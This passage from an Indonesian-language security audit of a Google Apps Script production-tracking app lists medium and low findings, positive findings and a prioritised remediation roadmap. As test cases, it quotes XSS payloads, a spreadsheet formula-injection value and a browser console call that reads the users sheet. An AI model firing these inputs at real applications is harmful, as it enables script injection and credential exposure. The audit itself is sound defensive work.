  const src = fs.readFileSync(path.join(__dirname, '..', file), 'utf8');
  const re = /^function\s+([A-Za-z0-9_]+)/gm;
  let match;
  while ((match = re.exec(src)) !== null) {
    const name = match[1];
    if (!PUBLIC_API.has(name) && !name.endsWith('_')) {
      unexpected.push(file + ':' + name);
    }
  }
}

if (unexpected.length) {
  console.error('Fungsi top-level tidak diizinkan:');
  console.error(unexpected.join('\n'));
  process.exit(1);
}
console.log('Public API OK (' + PUBLIC_API.size + ' fungsi).');
```

Catatan:

- `doGet` memang harus top-level; ia tidak mengembalikan data sensitif.
- `include` sebaiknya diberi suffix `_` atau dihapus dari daftar publik.
- Tes ini hanya memeriksa deklarasi `function` di awal baris; tambahkan pemeriksaan untuk `const foo = function` jika pola itu dipakai.
- Jalankan di CI/pre-push, bukan hanya manual. Ini murah dan mencegah regresi C-01.

### 9.5 Struktur file yang disarankan

```
Code.js                 // doGet, include, routing halaman
Api.js                  // HANYA endpoint publik + securityCheck
AuthService.js          // login/logout/session (internal)
ProductionService.js    // start/end/complete/change
UllService.js           // process/add/reprocess/correct
WoService.js            // register/update/delete/search/migrate
HistoryService.js       // daily/overall/chart/pagination
DashboardService.js     // dashboard read models
Repository.js           // getSheetData_, appendRow_, updateRow_, requireSheet_
CacheRepository.js      // getCache_, setCache_, versioning
Security.js             // hash, RBAC, audit
Errors.js               // AppError, error codes
Setup.js                // installDatabase (jangan dipublikasikan)
```

Pemisahan ini bukan kosmetik: file `Api.js` menjadi satu-satunya tempat yang perlu diaudit untuk permukaan RPC. Semua fungsi di file service dapat diberi suffix `_` atau dibungkus IIFE.

### 9.6 Tooling yang disarankan

- **ESLint** dengan global `SpreadsheetApp`, `CacheService`, `LockService`, `Utilities`, `HtmlService`, `google`, dan `console`. Aturan minimal: `no-undef`, `no-unused-vars`, `no-empty`, `eqeqeq`, `no-var`, `prefer-const`.
- **Prettier** untuk format konsisten; encoding UTF-8 tanpa BOM.
- **Jest** + mock `SpreadsheetApp`/`CacheService` untuk unit test fungsi murni (sanitasi, agregasi, validasi status, parsing tanggal).
- **clasp** untuk push/deploy; simpan `.clasprc.json` di luar repo.
- **Git** dan `.gitignore` (project ini belum berupa repo Git):
  ```
  .clasprc.json
  node_modules/
  .env
  *.log
  ```
  `scriptId` di `.clasp.json` bukan rahasia, tetapi tetap jangan dipublikasikan bersama URL deployment.

---

## 10. Temuan Medium

### M-01 — `SPREADSHEET_ID` kosong dan fallback ke spreadsheet aktif

**Severity:** Medium  
**Lokasi:** `Database.js:7`, `Database.js:42-48`, `Setup.js:9`

**Bukti**

```js
const SPREADSHEET_ID = ''; // Set by Setup.gs or manually

function getSpreadsheet() {
  if (SPREADSHEET_ID) return SpreadsheetApp.openById(SPREADSHEET_ID);
  return SpreadsheetApp.getActiveSpreadsheet();
}
```

**Dampak**

- Pada web app standalone, `getActiveSpreadsheet()` dapat mengembalikan `null` karena tidak ada spreadsheet aktif. Semua operasi kemudian gagal dengan pesan yang membingungkan.
- Pada script bound, fallback ini “kebetulan” berfungsi, tetapi membuat perilaku bergantung pada konteks eksekusi.
- Tidak ada validasi bahwa spreadsheet yang terbuka adalah spreadsheet yang benar. Salah binding berarti data masuk ke file yang salah.
- `Setup.installDatabase()` juga memakai `getActiveSpreadsheet()` dan hanya memeriksa `null`, bukan identitas spreadsheet.

**Rekomendasi**

- Wajibkan `SPREADSHEET_ID` dari **Script Properties** (`PropertiesService.getScriptProperties().getProperty('SPREADSHEET_ID')`), bukan konstanta kosong.
- Validasi saat startup: `openById`, cek nama sheet wajib, dan cache hasilnya.
- Untuk pengembangan, gunakan property terpisah `SPREADSHEET_ID_DEV` dan `SPREADSHEET_ID_PROD`.
- Jangan fallback ke `getActiveSpreadsheet()` di produksi; fail fast dengan pesan yang jelas.

---

### M-02 — Password hashing lemah dan tidak ada kebijakan password

**Severity:** Medium  
**Lokasi:** `Security.js:95-104`, `Setup.js:58,71`, `Code.js:25-56`

**Bukti**

```js
function hashPassword(password, salt) {
  let hash = salt + password + salt;
  for (let i = 0; i < 1000; i++) {
    const rawHash = Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, hash);
    hash = rawHash.map(...).join('');
  }
  return hash;
}
```

**Dampak**

- 1.000 iterasi SHA-256 jauh di bawah praktik modern (PBKDF2/scrypt/Argon2). Aplikasi ini memang tidak punya PBKDF2 native di Apps Script, tetapi 1.000 iterasi tetap cepat di GPU.
- Tidak ada panjang minimum, kompleksitas, cek password umum, atau larangan password sama dengan email.
- `changeUserPassword()` tidak memvalidasi `newPassword` sama sekali; admin bisa menyetel password kosong atau satu karakter.
- Password default `admin123`/`op123` (C-02) membuat hash yang lemah menjadi tidak relevan sebagai pertahanan terakhir.

**Rekomendasi**

- Minimal 12 karakter, cek terhadap daftar password umum, dan tolak password yang mengandung email/username.
- Naikkan iterasi secukupnya (uji waktu eksekusi; jangan sampai login >2 detik) atau gunakan HMAC-SHA256 berulang dengan salt + pepper dari Script Properties.
- Bandingkan hash dengan constant-time comparison sederhana (loop XOR) untuk menghindari timing leak, meskipun risiko praktisnya kecil.
- Ganti password default saat instalasi; paksa reset pada login pertama.
- Untuk jangka panjang, pertimbangkan Google Identity/Firebase Authentication agar hashing dan MFA dikelola oleh platform.

---

### M-03 — Lockout per email dapat dipakai untuk denial of service

**Severity:** Medium  
**Lokasi:** `Auth.js:16-21`, `Auth.js:58-65`

**Bukti**

```js
const failKey = 'LOGIN_FAIL_' + email.replace(/[^a-z0-9]/gi, '_');
const failCount = parseInt(getCache(failKey) || '0', 10);
if (failCount >= 5) {
  throw new Error('Akun sementara dikunci ...');
}
```

**Dampak**

- Penyerang yang mengetahui email admin dapat mengirim 5 password salah dan mengunci akun tersebut selama 15 menit.
- Tidak ada pembeda antara percobaan dari IP/device berbeda; satu penyerang dapat memblokir semua operator.
- Lockout disimpan di cache; eviction atau cache miss menghapus lockout sebelum waktunya.

**Rekomendasi**

- Gabungkan counter per akun dan per IP/device; beri delay progresif, bukan lockout total.
- Kirim notifikasi/audit ke admin saat ambang tertentu tercapai.
- Gunakan CAPTCHA atau verifikasi tambahan setelah beberapa kegagalan.
- Simpan lockout di sheet/Properties jika harus tahan cache eviction.

---

### M-04 — Tidak ada rate limit pada endpoint authenticated

**Severity:** Medium  
**Lokasi:** `Security.js:11-35`, `CommonJS.html:253-286`

**Bukti**

`securityCheck()` hanya memvalidasi token, role, dan `requestId`. Tidak ada counter per user/action. Polling client berjalan setiap 5 detik.

**Dampak**

- User yang sudah login (atau token yang dicuri) dapat memanggil endpoint berat berulang kali.
- Karena `USER_DEPLOYING`, semua request memakai 30 slot eksekusi owner; satu client yang looping dapat mengganggu semua user.
- `checkDataVersion()` murah, tetapi `getDashboardData()` dan history tidak.

**Rekomendasi**

- Tambahkan rate limit per `userId + action` di `CacheService` (mis. maksimum N panggilan per menit).
- Terapkan backoff di client dan batas konkurensi per halaman.
- Untuk endpoint berat, gunakan antrean/lock dan kembalikan `429`-equivalent (`AppError('RATE_LIMITED')`).
- Pantau jumlah eksekusi simultan di dashboard Apps Script.

---

### M-05 — Cache `WO_MASTER` dapat melewati batas 100 KB

**Severity:** Medium  
**Lokasi:** `WOMaster.js:13-37`, `Cache.js:40-47`

**Bukti**

```js
setCache(CACHE_KEYS.WO_MASTER, woList, 60);
```

`woList` berisi seluruh WO beserta semua field. `CacheService` membatasi 100 KB per key.

**Dampak**

- Jika JSON `woList` >100 KB, `cache.put()` dapat melempar error. Karena tidak ada `try/catch`, `getWOMasterData()` gagal total, bukan fallback ke sheet.
- Semakin banyak WO, semakin besar payload dan semakin lama serialisasi/deserialisasi.
- Cache 60 detik mengurangi stale, tetapi tidak menghilangkan biaya baca pertama.

**Rekomendasi**

- Cache hanya field yang dibutuhkan UI (`id`, `woNumber`, `articleName`, `status`, `actualBox`) atau chunk per halaman.
- Bungkus `put` dengan `try/catch`; jika gagal, lanjutkan dengan data sheet dan catat warning.
- Pertimbangkan tidak meng-cache seluruh daftar; gunakan query/index berdasarkan WO number.

---

### M-06 — `generateId()` berisiko collision pada volume tinggi

**Severity:** Medium  
**Lokasi:** `Utils.js:117-121`

**Bukti**

```js
const ts = formatTz(new Date(), 'yyMMddHHmmss');
const rand = Math.random().toString(36).substring(2, 6).toUpperCase();
return (prefix ? prefix + '-' : '') + ts + '-' + rand;
```

**Dampak**

- Timestamp hanya sampai detik; randomness hanya 4 karakter base36 (~1,7 juta kombinasi).
- `processULL` membuat banyak baris dalam satu detik (hingga 99). Peluang collision meningkat secara birthday-paradox, meskipun masih kecil untuk volume normal.
- `Math.random()` bukan cryptographic RNG; ID bisa diprediksi.

**Rekomendasi**

- Gunakan `Utilities.getUuid()` untuk ID, atau UUID + prefix.
- Jika ID harus mudah dibaca, tambahkan counter atomik di `CacheService`/Script Properties atau gunakan `Utilities.getUuid().slice(0, 8)`.
- Pastikan kolom ID memiliki validasi unik sebelum append.

---

### M-07 — `sanitize()` hanya trim; validasi input tidak memadai

**Severity:** Medium  
**Lokasi:** `Utils.js:94-97`, `WOMaster.js:99-111`, `ULLcontrol.js:54-57`

**Bukti**

```js
function sanitize(str) {
  if (str === null || str === undefined) return '';
  return String(str).trim();
}
```

**Dampak**

- Tidak ada batas panjang, karakter kontrol, newline, atau validasi format WO.
- `registerWO()` hanya memeriksa `woNumber` tidak kosong; nilai seperti `=IMPORTXML(...)` atau string 10.000 karakter tetap diterima.
- `sanitizeNumber()` mengubah input invalid menjadi `min`, sehingga qty `"abc"` menjadi 1, bukan error. Operator bisa memproses 1 ULL tanpa sadar.
- Formula injection (H-04) dan stored XSS (H-03) diperparah oleh validasi yang longgar.

**Rekomendasi**

- Definisikan validator per field: `validateWoNumber_()` (regex `^[A-Za-z0-9._/-]{1,50}$`), `validateName_()`, `validateQty_()`.
- Tolak input invalid dengan `AppError('VALIDATION', ...)`, jangan diam-diam mengganti ke nilai minimum.
- Batasi panjang semua string; buang karakter kontrol (`\x00-\x1F`) kecuali newline yang memang diizinkan.
- Untuk nilai yang akan ditulis ke sheet, prefix `'` jika diawali `=`, `+`, `-`, atau `@` (lihat H-04).

---

### M-08 — Parsing tanggal bergantung timezone dan string

**Severity:** Medium  
**Lokasi:** `Utils.js:25-32`, `History.js:13,209-210`, `History.js:323-327`

**Bukti**

```js
const targetDate = rawDate && /^\d{4}-\d{2}-\d{2}$/.test(rawDate)
  ? new Date(rawDate)
  : getNow();
```

**Dampak**

- `new Date('2026-11-08')` diparse sebagai UTC, bukan Asia/Jakarta. Untuk Jakarta (+7) hasilnya masih hari yang sama, tetapi kode menjadi rapuh jika timezone script berubah atau dipakai di region lain.
- `formatTz()` mengembalikan `''` untuk input invalid (E-07), sehingga filter tanggal bisa menghasilkan hasil kosong tanpa error.
- Mencampur `Date` object dari sheet, string `yyyy-MM-dd`, dan string ISO di satu alur meningkatkan risiko bug sorting/filter.

**Rekomendasi**

- Gunakan satu fungsi parsing eksplisit: `parseSheetDate_(value)` yang menangani `Date`, `yyyy-MM-dd`, dan ISO, lalu mengembalikan `Date` di timezone `Asia/Jakarta` atau epoch millis.
- Simpan timestamp di sheet sebagai ISO 8601 dengan timezone (`2026-11-08T14:30:00+07:00`) atau sebagai `Date` yang konsisten.
- Jangan memakai `new Date(string)` langsung di banyak tempat; pusatkan di `Utils`.
- Tambahkan unit test untuk `2026-01-01`, `2026-12-31`, dan pergantian hari produksi 07:00.

---

### M-09 — Tidak ada versioning/schema migration

**Severity:** Medium  
**Lokasi:** `Setup.js:8-44`, `Database.js:25-38`, `Status.js:60-...`

**Bukti**

`installDatabase()` hanya membuat sheet/header jika kosong. `COLS` adalah indeks hardcoded. Tidak ada `SCHEMA_VERSION` atau fungsi migrasi.

**Dampak**

- Menambah/ mengubah kolom di sheet tanpa mengubah `COLS` akan membuat data terbaca di kolom yang salah.
- `HISTORY_SUMMARY` tidak memiliki `RUN_ID` (H-06); migrasi ke skema baru tidak punya jalur aman.
- Deploy versi baru bisa berjalan di spreadsheet lama tanpa validasi header.

**Rekomendasi**

- Tambahkan sheet `SCHEMA_VERSION` atau baris di `CONFIG` (`SCHEMA_VERSION=2`).
- Tulis `migrateSchema_(from, to)` yang idempotent dan mencatat perubahan.
- Saat startup, validasi header sheet wajib; jika tidak cocok, fail fast dengan instruksi migrasi.
- Jangan mengandalkan posisi kolom saja; pertimbangkan header-based mapping untuk data yang sering berubah.

---

### M-10 — Cache CONFIG 6 jam membuat perubahan manual tidak langsung terlihat

**Severity:** Medium  
**Lokasi:** `Cache.js:14-19`, `Database.js:108-121`

**Bukti**

```js
const CACHE_TTL = { CONFIG: 21600, ... };
```

**Dampak**

- Admin yang mengubah `SESSION_TIMEOUT`, `MAX_ULL_PER_PROCESS`, atau konfigurasi lain di sheet harus menunggu hingga 6 jam atau membersihkan cache manual.
- `getConfigValue()` dipakai untuk keputusan keamanan (session timeout) dan batas operasional; nilai stale bisa menyebabkan perilaku tak terduga.

**Rekomendasi**

- Turunkan TTL CONFIG ke 5-15 menit, atau sediakan `refreshConfigCache_()` yang dipanggil setelah edit.
- Tambahkan menu admin “Refresh Config” yang memanggil `removeCache(CACHE_KEYS.CONFIG)`.
- Catat `updatedAt` di CONFIG dan bandingkan versi.

---

### M-11 — Penulisan multi-sheet tidak atomik

**Severity:** Medium  
**Lokasi:** `ULLcontrol.js:70-100`, `Correction.js`, `Status.js`, `Production.js`

**Bukti**

`processULL()` menulis `PRODUCTION_LOG` (appendRows) lalu `PRODUCTION_RUN` (updateRow). `startProduction()` menulis `PRODUCTION_RUN` lalu `HISTORY_SUMMARY`/`WO_MASTER`. Tidak ada transaksi.

**Dampak**

- Jika penulisan kedua gagal (sheet penuh, quota, lock, error sementara), data log dan total menjadi tidak sinkron.
- Retry dari client dapat menduplikasi log jika `requestId` tidak tersimpan permanen.
- `syncWOActuals()` berikutnya mungkin “memperbaiki” total, tetapi bisa juga menutupi kehilangan data.

**Rekomendasi**

- Terapkan pola **write-ahead + reconciliation**: tulis log dengan `REQUEST_ID`, lalu update total; jika update gagal, tandai run sebagai `NEEDS_RECONCILE`.
- Jalankan rekonsiliasi saat start/end shift dan melalui menu admin.
- Simpan `REQUEST_ID` di sheet (bukan hanya cache) dan cek duplikat sebelum append.
- Untuk operasi kritikal, pertimbangkan satu sheet `EVENTS` sebagai source of truth dan turunkan total dengan query/agregasi.

---

### M-12 — Pesan error server bocor ke client

**Severity:** Medium  
**Lokasi:** `CommonJS.html:133-135`, `CommonJS.html:170-181`

**Bukti**

```js
.withFailureHandler(err => {
  const message = err && err.message ? err.message : String(err || 'Terjadi kesalahan pada server.');
  reject(new Error('Server ' + functionName + ': ' + message));
});
```

**Dampak**

- Nama sheet, detail parameter, atau pesan internal bisa terlihat oleh user/attacker.
- `functionName` juga membocorkan struktur API.
- Tidak ada `errorId` untuk menghubungkan laporan user dengan log server.

**Rekomendasi**

- Server mengembalikan `AppError` dengan `code` dan pesan aman; detail lengkap hanya di `console.error`/Stackdriver.
- Client menampilkan pesan generik + `ref` (UUID) yang bisa dicari admin.
- Jangan menyertakan nama fungsi internal di pesan user.
- Untuk error validasi, tampilkan field yang salah; untuk error internal, tampilkan “hubungi admin dengan ref”.

---

### M-13 — Data WO diambil tanpa paginasi dan dengan field berlebih

**Severity:** Medium  
**Lokasi:** `WOMaster.js:10-67`, `WOMaster.js:72-97`

**Bukti**

`getWOMasterData()` mengembalikan seluruh WO; `getWOList()` mengembalikan semua field ke client. Tidak ada parameter page/limit.

**Dampak**

- Semakin banyak WO, semakin besar payload dan waktu render.
- Client menerima `actualBox`, `actualULL`, `targetULL`, dan `id` internal yang belum tentu dibutuhkan di halaman registrasi.
- Data minimization membantu mengurangi dampak XSS/data leak.

**Rekomendasi**

- Tambahkan pagination (`page`, `limit`) dan filter status.
- Kembalikan hanya field yang dipakai halaman.
- Untuk dropdown, gunakan endpoint ringan `getAvailableWOList()` yang sudah ada dan batasi field.
- Terapkan rate limit pada endpoint list.

---

### M-14 — Audit log tidak tamper-evident dan read access tidak dicatat

**Severity:** Medium  
**Lokasi:** `Security.js:46-90`, `Database.js:66-72`

**Bukti**

Audit log adalah baris spreadsheet biasa tanpa hash chain, signature, atau kolom `PREV_HASH`. Siapa pun yang punya akses edit ke spreadsheet dapat mengubah/menghapusnya. Pembacaan data sensitif (USERS, history) tidak dicatat.

**Dampak**

- Investigasi insiden tidak dapat membuktikan bahwa log tidak dimodifikasi.
- Akses baca ke data produksi/kredensial tidak terlihat.
- Jika audit log gagal ditulis, tidak ada indikator.

**Rekomendasi**

- Tambahkan `PREV_HASH` dan `ENTRY_HASH` (hash dari entry + prev hash) untuk tamper evidence.
- Simpan salinan audit ke sheet terpisah/Cloud Logging secara berkala.
- Catat event `READ_SENSITIVE` untuk akses `USERS`, `HISTORY`, dan `AUDIT_LOG` oleh admin.
- Batasi edit spreadsheet hanya untuk owner; gunakan proteksi range/sheet.

---

### M-15 — `updateRow()` dapat menulis ke sheet kosong tanpa header

**Severity:** Medium  
**Lokasi:** `Database.js:84-101`

**Bukti**

```js
const lastRow = sheet.getLastRow();
const actualRow = rowIndexZeroBased + 2;
if (actualRow < 2 || (lastRow > 0 && actualRow > lastRow + 1)) {
  throw new Error('updateRow: Row out of bounds ...');
}
```

Jika `lastRow === 0`, kondisi kedua tidak dievaluasi (`lastRow > 0` false), sehingga `actualRow = 2` dianggap valid dan menulis ke baris 2 pada sheet kosong.

**Dampak**

- Data ditulis tanpa header; `getSheetData()` kemudian menganggap baris 1 sebagai header dan melewatkan data aktual.
- Sulit dideteksi karena tidak ada error.

**Rekomendasi**

- Validasi `lastRow >= 1` dan header ada sebelum update.
- Gunakan `requireSheet_()` + `assertHeader_()`.
- Jika sheet kosong, arahkan ke `appendRow_()` atau lempar error yang jelas.

---

### M-16 — Validasi nama fungsi di client bukan kontrol keamanan

**Severity:** Medium  
**Lokasi:** `CommonJS.html:120-145`

**Bukti**

```js
if (!/^[A-Za-z][A-Za-z0-9_]*$/.test(functionName)) {
  reject(new Error('Nama fungsi server tidak valid.'));
  return;
}
```

**Dampak**

- Regex ini hanya memastikan nama fungsi “terlihat valid”; siapa pun dapat membuka console dan memanggil `google.script.run.getSheetData('USERS')` langsung.
- Validasi client memberi rasa aman palsu dan tidak menghalangi attacker.
- Allowlist sebenarnya harus ada di server (C-01).

**Rekomendasi**

- Pindahkan allowlist ke server: hanya fungsi publik yang boleh dipanggil, sisanya `_`.
- Client boleh tetap memvalidasi nama untuk mencegah typo, tetapi jangan pernah menganggapnya sebagai security boundary.
- Tambahkan tes otomatis yang memanggil fungsi internal dan memastikan gagal.

## 11. Temuan Low

| # | Temuan | Lokasi | Dampak | Rekomendasi |
|---|---|---|---|---|
| L-01 | `scriptId` disimpan di `.clasp.json` | `.clasp.json` | Bukan secret, tetapi mengidentifikasi project dan memudahkan targeted phishing/enumeration. | Jangan commit URL deployment; perlakukan `scriptId` sebagai informasi internal. |
| L-02 | Karakter mojibake pada komentar/string | `Database.js:103`, `History.js:3`, `Production.js:3`, banyak file | Membingungkan pembaca, bisa merusak string user-facing jika ikut ter-encode. | Simpan semua file sebagai UTF-8 tanpa BOM; tambahkan pemeriksaan encoding di CI. |
| L-03 | Masih ada `var` | `History.js:491,498`, `ULLControl.html:278-328` | Scope function-level, rawan bug hoisting. | Ganti dengan `const`/`let`. |
| L-04 | Fungsi sangat panjang dan duplikasi | `History.js:303-508` (`getChartData`), `DashboardMonitoring.html` | Sulit diuji dan diubah; risiko regresi. | Pecah menjadi fungsi murni: filter, bucket, format, render. |
| L-05 | Magic numbers tersebar | `Security.js:97` (1000), `Auth.js:19` (5), `Menu.js:190` (30 hari), `Cache.js:14-19` | Perubahan kebijakan harus mencari angka di banyak file. | Pindahkan ke konstanta bernama atau CONFIG. |
| L-06 | `console.log`/`warn` di produksi | `CommonJS.html:69,315,340`; `DashboardAdmin.html:206` | Log browser tidak terpusat dan bisa membocorkan detail. | Gunakan logger dengan level; kirim error penting ke server/Stackdriver. |
| L-07 | Komentar stale dan padding baris kosong | Banyak file (mis. `Session.js:16`, `Status.js:137-175`) | Menyesatkan pembaca; file terlihat lebih besar dari isinya. | Hapus komentar usang dan baris kosong berlebihan; dokumentasikan perilaku aktual. |
| L-08 | Nama file/ekstensi tidak konsisten | `ULLcontrol.js` vs `ULLControl.html`; `.js` untuk Apps Script | Membingungkan saat mencari file; `clasp` memetakan `.js`/`.gs`. | Standarkan penamaan (mis. `UllControl.js`) dan dokumentasikan konvensi. |
| L-09 | Tidak ada README/runbook | Root project | Onboarding dan pemulihan insiden bergantung pada pengetahuan tacit. | Buat README: arsitektur, setup, deployment, rotasi password, backup/restore, kontak. |
| L-10 | Belum ada Git dan `.gitignore` | Root project | Tidak ada history, review, atau rollback; risiko kehilangan perubahan. | Inisialisasi Git, commit baseline, tambahkan `.gitignore` untuk `.clasprc.json`, `node_modules`, `.env`, log. |
| L-11 | Tidak ada CSP/security header eksplisit | `Index.html`, `Code.js` | GAS membatasi kemampuan set header; XSS masih mungkin. | Fokus pada escaping; jika memungkinkan, tambahkan meta CSP yang kompatibel dan uji. |
| L-12 | Tidak ada monitoring eksekusi | Seluruh project | Timeout/quota error baru diketahui dari user. | Aktifkan alert Stackdriver/Apps Script dashboard; catat durasi endpoint. |

---

## 12. Temuan Positif

Hal-hal berikut sudah baik dan sebaiknya dipertahankan saat refactor:

1. **Tidak ada `UrlFetchApp`.** Tidak ada panggilan HTTP eksternal, sehingga tidak ada URL Fetch quota, SSRF, atau exfiltration melalui endpoint pihak ketiga.
2. **Tidak ada secret hardcoded yang bersifat cloud.** Tidak ditemukan API key, private key, Bearer token, atau service account JSON. Yang ada hanya password default (C-02) dan `scriptId` (bukan secret).
3. **Tidak ada `eval`, `new Function`, atau `document.write`.** Mengurangi risiko code injection.
4. **Pemisahan modul yang jelas.** `Auth`, `Session`, `Security`, `Database`, `Production`, `Correction`, `Status`, `History`, `WOMaster`, `Dashboard`, `Menu` dipisahkan berdasarkan tanggung jawab.
5. **Konstanta sheet dan kolom terpusat.** `SHEET_NAMES` dan `COLS` mengurangi magic string/indeks di seluruh kode.
6. **`withLock()` pada operasi tulis utama.** `startProduction`, `processULL`, `registerWO`, `correctULL`, dan lainnya memakai `LockService`, sehingga mengurangi race condition antar user.
7. **RBAC dasar sudah ada.** Hampir semua endpoint bisnis memanggil `securityCheck(token, requestId, roles)`.
8. **Audit dan auth log terpisah.** `AUDIT_LOG` untuk operasi, `AUTH_LOG` untuk login/logout; struktur konsisten.
9. **Cache data version yang murah.** `checkDataVersion()` hanya membaca cache dan mengembalikan `-1` untuk session invalid; polling tidak selalu menyentuh spreadsheet.
10. **Polling tidak menumpuk.** Client memakai `setTimeout` berantai, bukan `setInterval`, sehingga request baru dijadwalkan setelah request sebelumnya selesai.
11. **Idle slowdown.** Polling melambat dari 5 detik ke 15 detik setelah 60 detik tanpa interaksi.
12. **`sessionStorage`, bukan `localStorage`.** Token tidak persist setelah tab ditutup; tidak ada token di URL.
13. **Sebagian besar halaman memakai `Helpers.escapeHtml()`.** XSS tidak tersebar merata; masalah utama terisolasi di `WORegistration.html` dan `ULLControl.html`.
14. **Pagination dan retry di beberapa halaman history.** `DailyHistory`, `WOProgressHistory`, dan `WORegistration` memiliki retry terbatas; ini pola yang baik.
15. **`STACKDRIVER` dan V8 aktif.** Error dapat tercatat dan runtime modern tersedia.
16. **`doLogout()` menghapus session.** Walaupun belum ada revocation global, logout dasar sudah benar.
17. **`requestId` dan double-submit check sudah dicoba.** Fondasinya ada; perlu diperkuat menjadi idempotensi persisten.
18. **`appendRows()` sudah ada.** Menunjukkan kesadaran batch write; tinggal digunakan lebih konsisten dan `flush()` dihilangkan.

---

## 13. Roadmap Perbaikan

### 13.1 Prinsip prioritas

- **P0 = hentikan pendarahan.** Harus selesai sebelum aplikasi dipakai dengan data nyata atau diekspos ke user lain.
- **P1 = integritas dan skala.** Selesaikan dalam 1-2 minggu; mencegah kehilangan data dan menurunkan biaya operasional.
- **P2 = fondasi jangka panjang.** Test, observability, migrasi, dan dokumentasi.

### 13.2 P0 — 0-72 jam

| # | Aksi | Detail | Exit criteria |
|---|---|---|---|
| P0-1 | Bekukan akses publik | Ubah `access` ke `DOMAIN`/`MYSELF`; hapus `ALLOWALL`; redeploy; revoke URL lama. | Akun di luar domain dan tanpa login tidak bisa membuka app. |
| P0-2 | Tutup RPC surface | Rename semua fungsi internal dengan suffix `_` atau pindahkan ke IIFE; hanya sisakan endpoint publik di `Api.js`. | `google.script.run.getSheetData('USERS')`, `createSession`, `setCache`, `appendRow`, `installDatabase` gagal. |
| P0-3 | Hapus default credentials | Hapus seeding `admin123`/`op123`; rotasi password admin/operator; paksa reset. | Login dengan password default gagal; tidak ada akun default di `USERS`. |
| P0-4 | Cabut session lama | Tambahkan `sessionVersion`/`passwordChangedAt` per user; invalidasi semua session user saat password berubah atau akun dinonaktifkan. | Session lama langsung ditolak setelah perubahan password/status. |
| P0-5 | Perbaiki XSS | Escape `woNumber` di `WORegistration.html:247`; gunakan event delegation, bukan inline `onclick`; escape `ArticleName`/`ArticleNumber`/`WONumber` di `ULLControl.html:249-250`. | Payload `<img src=x onerror=alert(1)>` dan `');alert(1);//` tidak mengeksekusi script. |
| P0-6 | Cegah formula injection | Validasi format WO/ID; prefix `'` untuk nilai yang diawali `=`, `+`, `-`, `@`; batasi panjang. | Sel yang diisi `=IMPORTXML(...)` diperlakukan sebagai teks. |
| P0-7 | Fail fast pada sheet hilang | Ganti `if (!sheet) return` dengan `requireSheet_()`; verifikasi hasil tulis. | Menghapus sheet sementara membuat request gagal dengan error jelas, bukan sukses palsu. |
| P0-8 | Perbaiki urutan `startProduction` | Validasi WO baru sebelum `reconcileGhostProductions`; jangan menutup produksi aktif tanpa konfirmasi. | Memulai WO B saat WO A RUNNING menghasilkan error, bukan menutup WO A. |
| P0-9 | Validasi status | `changeProductionStatus` hanya menerima `END_SHIFT`, `COMPLETE_WO`, `CHANGE_MODEL`; jadikan private. | Status arbitrer ditolak. |
| P0-10 | Perbaiki history summary | Tambahkan `RUN_ID`; jangan overwrite sesi WO yang sama di hari yang sama; gunakan upsert berdasarkan `RUN_ID`. | Dua sesi WO sama di hari yang sama menghasilkan dua baris, bukan satu yang tertimpa. |

### 13.3 P1 — 1-2 minggu

| # | Aksi | Detail | Exit criteria |
|---|---|---|---|
| P1-1 | Koreksi soft delete | Jangan hapus baris `PRODUCTION_LOG`; tandai `VOID`/`CORRECTED`, isi `ORIGINAL_LOG_ID`, simpan alasan dan pelaku. | Riwayat koreksi dapat direkonstruksi; tidak ada baris hilang permanen. |
| P1-2 | Arsip konsisten | Samakan sumber data history/chart dengan `PRODUCTION_LOG` + `ARCHIVE_LOG`; cegah double-count; lock dan verifikasi saat arsip. | Total WO dan laporan sama sebelum/sesudah arsip. |
| P1-3 | Batch write | Hapus `flush()` per operasi; `updateRow` satu `setValues`; `finalizeHistorySummaryStatus` satu range; audit batch. | Waktu update turun signifikan; tidak ada per-cell write di loop. |
| P1-4 | Pointer produksi aktif | Simpan `ACTIVE_RUN_ID`/row di CONFIG; hilangkan full scan `PRODUCTION_RUN`. | `getActiveProduction()` membaca O(1), bukan O(rows). |
| P1-5 | Total inkremental | Update `WO_MASTER` saat log ditulis; rekonsiliasi terjadwal. | `syncWOActuals()` tidak lagi memindai seluruh log di jalur request. |
| P1-6 | Pagination server-side | History dan WO list memakai `page`/`limit` dan range baca terbatas. | Payload dan waktu render stabil saat data bertambah. |
| P1-7 | Polling lebih murah | 15-30 detik aktif, 60 detik idle, backoff, pause saat tab hidden, jitter. | Beban request turun tanpa kehilangan realtime yang berarti. |
| P1-8 | Error handling | `requireSheet_`, `AppError`, correlation ID, audit fallback, lock retry. | Tidak ada `catch` kosong; error user punya `ref`. |
| P1-9 | OAuth & deployment | Scope eksplisit, `SPREADSHEET_ID` dari Script Properties, pisahkan dev/prod. | Project OAuth Scopes sesuai; tidak ada fallback spreadsheet aktif. |
| P1-10 | Rate limit | Counter per user/action; batas endpoint berat. | Satu client tidak dapat membanjiri server. |

### 13.4 P2 — 2-6 minggu

| # | Aksi | Detail | Exit criteria |
|---|---|---|---|
| P2-1 | Test suite | Unit test fungsi murni + static allowlist test + integration test di salinan sheet. | CI gagal jika ada fungsi internal terekpos atau logika inti rusak. |
| P2-2 | Lint/format | ESLint + Prettier + encoding UTF-8. | `npm run lint` bersih; tidak ada `var`/`no-undef`. |
| P2-3 | Schema migration | `SCHEMA_VERSION`, `migrateSchema_`, validasi header. | Deploy versi baru aman di sheet lama. |
| P2-4 | Observability | `PERF_LOG`, durasi endpoint, alert timeout/quota, dashboard eksekusi. | Ada metrik p95 dan alert sebelum user melapor. |
| P2-5 | Audit tamper-evident | `PREV_HASH`/`ENTRY_HASH`, salinan log, proteksi sheet. | Perubahan log dapat dideteksi. |
| P2-6 | Backup/restore | Salinan spreadsheet harian, uji restore, dokumentasi. | RTO/RPO disepakati dan diuji. |
| P2-7 | Pertimbangkan database | Jika volume >100 ribu log atau user >50, pertimbangkan Firestore/Cloud SQL + API. | Keputusan go/no-go berbasis metrik, bukan asumsi. |
| P2-8 | Dokumentasi | README, runbook insiden, diagram alur, kebijakan password. | Anggota tim baru dapat deploy tanpa bertanya. |

### 13.5 Gate sebelum produksi

Jangan nyatakan aplikasi “siap produksi” sebelum semua ini benar:

- [ ] Tidak ada endpoint internal yang dapat dipanggil dari browser.
- [ ] Tidak ada password default.
- [ ] Akses deployment tidak `ANYONE` (kecuali ada kontrol setara yang disetujui).
- [ ] XSS dan formula injection pada input WO sudah diuji dengan payload nyata.
- [ ] Session dapat dicabut saat password berubah/akun dinonaktifkan.
- [ ] `startProduction`, koreksi, dan history summary lulus skenario integritas.
